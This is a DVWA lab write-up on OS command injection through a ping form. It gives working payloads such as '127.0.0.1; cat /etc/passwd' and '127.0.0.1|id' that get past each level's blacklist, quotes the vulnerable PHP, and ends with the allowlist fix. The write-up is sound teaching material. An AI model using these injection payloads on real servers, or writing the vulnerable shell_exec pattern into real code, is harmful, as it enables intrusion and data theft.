# Command Injection (DVWA Writeup)

| | |
|---|---|
| **Vulnerability** | Command Injection |
| **OWASP** | A03:2021 – Injection |
| **Levels** | Low, Medium, High, and the Impossible fix |
| **Tools** | A web browser, or `curl` |
| **You will learn** | How a web app can be made to run your shell commands on its server |

## The idea

DVWA has a box where you type an IP address, and the server runs `ping` on it and shows you the result. The server builds a command line like this:

```php
$cmd = shell_exec( 'ping -c 4 ' . $target );
```

Your IP is glued onto the end of a real shell command. The shell treats `;`, `|` and `&` as "end of one command, start of the next". So if you can sneak one of those in, you can run your **own** command after the ping.

Log in as `admin` / `password`, set the level in **DVWA Security**, then type the payloads into the **IP address** box.

## Low

The Low code adds your input with no checks at all:

```php
$target = $_REQUEST[ 'ip' ];
$cmd = shell_exec( 'ping  -c 4 ' . $target );
```

Type:

```
127.0.0.1; id
```

The shell runs `ping -c 4 127.0.0.1`, then `id`. Real output (the `id` line comes after the ping replies):

```
uid=102(_dvwa) gid=102(_dvwa) groups=102(_dvwa)
```

That is the account the web server runs as. Now read a file:

```
127.0.0.1; cat /etc/passwd
```

Real output (first lines):

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
```

You are running commands on the server through a ping box.

## Medium

Medium removes `&&` and `;` from your input:

```php
$substitutions = array( '&&' => '', ';' => '' );
$target = str_replace( array_keys( $substitutions ), $substitutions, $target );
```

But it forgot the pipe `|`, which also chains commands. Type:

```
127.0.0.1 | id
```

Real output:

```
uid=102(_dvwa) gid=102(_dvwa) groups=102(_dvwa)
```

Lesson: a blacklist only blocks what the author remembered. One missing character is enough.

## High

High blocks a longer list — `||`, `&`, `;`, `-`, `$`, `(`, `)`, a backtick — and `| ` (a pipe **followed by a space**). Look at that last one carefully:

```php
'| '  => '',
```

It removes a pipe only when a space comes right after it. A pipe with **no** space is left alone. So this works:

```
127.0.0.1|id
```

...but `127.0.0.1| id` (with a space) is stripped and does nothing. Real output of the working one:

```
uid=102(_dvwa) gid=102(_dvwa) groups=102(_dvwa)
```

Lesson: a blacklist that is almost complete is still broken.

## The fix — Impossible

```php
$octet = explode( ".", $target );
if( is_numeric( $octet[0] ) && is_numeric( $octet[1] )
 && is_numeric( $octet[2] ) && is_numeric( $octet[3] ) && sizeof( $octet ) == 4 ) {
    $target = $octet[0] . '.' . $octet[1] . '.' . $octet[2] . '.' . $octet[3];
    $cmd = shell_exec( 'ping  -c 4 ' . $target );
}
```

Instead of removing bad characters, it **only allows good ones**. The input is split on `.` into four parts, and every part must be a number. Anything that is not four numbers is rejected before it ever reaches the shell. It also checks an anti-CSRF token.

That is the big lesson of command injection: don't try to list the dangerous characters (a blacklist). Decide what a valid input looks like and allow only that (an allowlist). Better still, don't build a shell command out of user input at all.

## Common mistakes

- **A space after the pipe at High.** `| id` is removed; `|id` is not.
- **Expecting `;` to work at Medium.** It is stripped — use `|`.
- **Looking in the wrong place for the output.** Your command's output comes right after the four ping replies.

## Practice

At Low, try `127.0.0.1; uname -a` to see the server's kernel, and `127.0.0.1; ls -la /var/www` to look around. Which user owns those files, and is it the same user you saw from `id`?

---

[← Brute Force](../brute-force/README.md) | [All DVWA writeups](../README.md) | [CSRF →](../csrf/README.md)
